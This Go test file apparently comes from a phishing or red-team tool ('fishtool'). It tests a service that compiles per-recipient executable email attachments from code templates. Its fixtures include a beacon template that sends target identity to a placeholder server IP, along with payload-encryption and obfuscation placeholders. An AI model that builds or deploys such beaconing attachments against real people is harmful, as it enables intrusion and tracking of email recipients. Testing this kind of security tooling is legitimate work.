package exebuild

import (
	"bytes"
	"context"
	"errors"
	"strings"
	"sync/atomic"
	"testing"

	"fishtool/internal/store"
)

type stubCompiler struct {
	calls    atomic.Int32
	checkErr error
}

func (c *stubCompiler) Compile(_ context.Context, src string) ([]byte, error) {
	c.calls.Add(1)
	return []byte("BIN:" + src), nil
}
func (c *stubCompiler) CheckMinGW() error { return c.checkErr }

type stubCTStore struct{ ct store.CodeTemplate }

func (s stubCTStore) GetCodeTemplate(context.Context, string) (store.CodeTemplate, error) {
	return s.ct, nil
}

type stubProfStore struct{ p store.PostProcessProfile }

func (s stubProfStore) GetProfile(context.Context, string) (store.PostProcessProfile, error) {
	return s.p, nil
}

func TestResolveStepConfigsAndPrecheck(t *testing.T) {
	comp := &stubCompiler{}
	svc := New(comp)
	svc.SetProfileStore(stubProfStore{store.PostProcessProfile{ID: "p1", Config: `[]`}})

	// Inline empty overrides stored DB JSON.
	cfgs, pid, err := svc.resolveStepConfigs(context.Background(), store.CodeTemplate{PostProcess: `[{"step":"zip"}]`}, nil, true)
	if err != nil || pid != "" || len(cfgs) != 0 {
		t.Fatalf("inline override = (%v,%q,%v)", cfgs, pid, err)
	}
	// Empty profile takes precedence cleanly.
	cfgs, pid, err = svc.resolveStepConfigs(context.Background(), store.CodeTemplate{PostProcessProfileID: "p1"}, nil, false)
	if err != nil || pid != "p1" || len(cfgs) != 0 {
		t.Fatalf("profile = (%v,%q,%v)", cfgs, pid, err)
	}
	if _, _, err := svc.resolveStepConfigs(context.Background(), store.CodeTemplate{PostProcess: `{bad`}, nil, false); err == nil {
		t.Fatal("expected invalid JSON error")
	}

	// Compiler check & empty source guard.
	svc2 := New(&stubCompiler{checkErr: errors.New("missing mingw")})
	svc2.SetCodeTemplateStore(stubCTStore{store.CodeTemplate{ID: "ct1", Code: "beacon::send()"}})
	if err := svc2.CheckCampaignAttachment(context.Background(), CampaignAttachmentRequest{CodeTemplateID: "ct1"}); err == nil || !strings.Contains(err.Error(), "mingw") {
		t.Fatalf("want mingw error, got %v", err)
	}
	svc.SetCodeTemplateStore(stubCTStore{store.CodeTemplate{ID: "ct1"}})
	if err := svc.CheckCampaignAttachment(context.Background(), CampaignAttachmentRequest{CodeTemplateID: "ct1"}); err == nil || !strings.Contains(err.Error(), "source is empty") {
		t.Fatalf("want empty source error, got %v", err)
	}
}

func TestTwoPhaseSlotCachingAndResidualCheck(t *testing.T) {
	comp := &stubCompiler{}
	svc := New(comp)
	svc.SetBeaconPublicKey(strings.Repeat("a", 64), "10001")
	src := `beacon::send(beacon::slot_value("{{PAYLOAD_ID}}"), beacon::slot_value("{{TARGET_LABEL}}"), "{{SERVER_IP}}");`
	svc.SetCodeTemplateStore(stubCTStore{store.CodeTemplate{ID: "ct1", Code: src, ServerIP: "1.2.3.4", ServerPort: 443}})

	a1, err := svc.BuildCampaignAttachment(context.Background(), CampaignAttachmentRequest{CodeTemplateID: "ct1", TargetLabel: "alice@example.com"})
	if err != nil {
		t.Fatalf("build 1: %v", err)
	}
	a2, err := svc.BuildCampaignAttachment(context.Background(), CampaignAttachmentRequest{CodeTemplateID: "ct1", TargetLabel: "bob@example.com"})
	if err != nil {
		t.Fatalf("build 2: %v", err)
	}
	if comp.calls.Load() != 1 {
		t.Fatalf("expected 1 base compile for 2 targets, got %d", comp.calls.Load())
	}
	if a1.Metadata.PayloadID == a2.Metadata.PayloadID || !bytes.Contains(a1.Data, []byte("alice@example.com")) || !bytes.Contains(a2.Data, []byte("bob@example.com")) {
		t.Fatal("per-target slot patching did not isolate identities")
	}

	// Bare identity token must fail slotGuard and trigger fallback per-target build.
	if slotGuard(`x = "{{PAYLOAD_ID}}";`) || !slotGuard(`x = beacon::slot_value("{{PAYLOAD_ID}}");`) {
		t.Fatal("slotGuard mismatch")
	}

	// Residual placeholder check catches disabled owner steps.
	errs, warns := FindResidualPlaceholders("a {{OBFUSCATE_KEY}} {{UNKNOWN_X}}", map[string]bool{}, map[string]string{"{{OBFUSCATE_KEY}}": "payload_encrypt"})
	if len(errs) != 1 || len(warns) != 1 {
		t.Fatalf("FindResidualPlaceholders = errs:%v warns:%v", errs, warns)
	}
	if got := maskSensitiveJSON(`{"password":"secret","plain":true}`); strings.Contains(got, "secret") || !strings.Contains(got, "***") {
		t.Fatalf("maskSensitiveJSON leaked secret: %s", got)
	}
}
